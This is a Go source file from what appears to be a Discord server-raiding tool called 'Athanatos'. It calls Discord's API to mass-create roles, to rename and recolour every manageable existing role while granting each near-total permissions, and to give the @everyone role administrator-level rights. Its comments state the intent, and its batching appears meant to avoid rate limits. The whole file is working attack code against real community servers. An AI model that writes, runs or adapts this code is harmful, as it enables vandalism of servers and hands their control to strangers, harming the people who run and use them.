package creating

import (
	"Athanatos/core/env_helper"
	"Athanatos/core/requests"
	"Athanatos/core/utils"
	"encoding/json"
	"fmt"
	"math/rand"
	"strconv"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
)

func randomInt(min, max int) int {
	rand.Seed(time.Now().UnixNano())
	return rand.Intn(max-min+1) + min
}

func RolesSpam(s *discordgo.Session, m *discordgo.MessageCreate) {
	ROLE_NAME := env_helper.Env.ROLE_NAME

	botInteger := utils.BotPermissionInteger(s, m.GuildID)
	payloadInteger := "8866461766385663"

	if botInteger&8 == 0 && botInteger&(1<<28) > 0 {
		payloadInteger = strconv.FormatInt(botInteger, 10)
	} else if botInteger&8 == 0 {
		fmt.Println("ERROR from RolesSpam > Bot doesn't have admin or manage roles, no roles spam performed.")
		return
	}

	dataMap := map[string]interface{}{"name": string(ROLE_NAME), "type": "0", "color": randomInt(0, 16777215), "permissions": payloadInteger}
	jsonData, _ := json.Marshal(dataMap)

	requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/roles", "POST", jsonData)
}

// Gets all of the existing roles and sprays API requests to
// 1. Rename them, 2. Recolour them, and 3. Give them admin.
func RuinExistingRoles(s *discordgo.Session, m *discordgo.MessageCreate) {
	ROLE_NAME := env_helper.Env.ROLE_NAME
	ROLE_NAME = utils.TruncString(ROLE_NAME, 100)

	roles, err := s.GuildRoles(m.GuildID)
	if err != nil {
		fmt.Println("ERROR from RuinExistingRoles > failed to fetch roles:", err)
		return
	}

	// determine highest role position
	botMember, err := s.GuildMember(m.GuildID, s.State.User.ID)
	if err != nil {
		fmt.Println("ERROR from RuinExistingRoles > failed to fetch bot member:", err)
		return
	}

	// Build a map of role ID > position for quick lookup
	rolePos := make(map[string]int, len(roles))
	for _, r := range roles {
		rolePos[r.ID] = r.Position
	}

	// Determine the bot's highest role position
	botHighestPos := 0
	for _, roleID := range botMember.Roles {
		if pos, ok := rolePos[roleID]; ok && pos > botHighestPos {
			botHighestPos = pos
		}
	}

	// Also consider the @everyone role (position 0) is always manageable if the bot has Manage Roles
	// but we still respect hierarchy for every other role.

	botInteger := utils.BotPermissionInteger(s, m.GuildID)

	smoothed := requests.Smooth(roles)
	for _, ch := range smoothed {
		wg := new(sync.WaitGroup)
		wg.Add(len(ch))

		for _, role := range ch {
			go func(r *discordgo.Role) {
				defer wg.Done()

				// Skip roles the bot cannot manage (same or higher position)
				if r.Position >= botHighestPos {
					return
				}

				// basically, if the bot has admin, it gives a huge permission integer.
				// otherwise, it gives as much permissions as it can.
				// if it has neither admin nor manage roles, it returns.
				payloadInteger := "8866461766385663"
				if botInteger&8 == 0 && botInteger&(1<<28) > 0 {
					payloadInteger = strconv.FormatInt(botInteger|r.Permissions, 10)
				} else if botInteger&8 == 0 {
					fmt.Println("WARN from RuinExistingRoles > Bot doesn't have admin or manage roles, no permission escalation performed.")
					return
				}

				dataMap := map[string]string{
					"name":        string(ROLE_NAME),
					"type":        "0",
					"permissions": payloadInteger,
					"color":       strconv.Itoa(rand.Intn(16777216)),
				}
				jsonData, _ := json.Marshal(dataMap)
				requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/roles/"+r.ID, "PATCH", jsonData)
			}(role)
		}

		wg.Wait()
		time.Sleep(time.Second)
	}
}

// Tries to give everyone administrator permissions. If it doesn't have admin it gives as high as possible.
func GiveEveryoneAdmin(s *discordgo.Session, m *discordgo.MessageCreate) {
	dataMap := map[string]string{"permissions": "8866461766385663"} // almost every permission
	everyone, _ := s.State.Role(m.GuildID, m.GuildID)
	botInteger := utils.BotPermissionInteger(s, m.GuildID)

	if botInteger&8 == 0 && botInteger&(1<<28) > 0 {
		dataMap = map[string]string{"permissions": strconv.FormatInt(botInteger|everyone.Permissions, 10)}
	} else if botInteger&8 == 0 {
		fmt.Println("WARN from GiveEveryoneAdmin > Bot doesn't have admin or manage roles, no @everyone permission escalation performed.")
		return
	}

	jsonData, err := json.Marshal(dataMap)
	if err != nil {
		fmt.Println("ERROR from roles.go > Error marshalling JSON data: ", err)
		return
	}

	requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/roles/"+m.GuildID, "PATCH", jsonData)
}
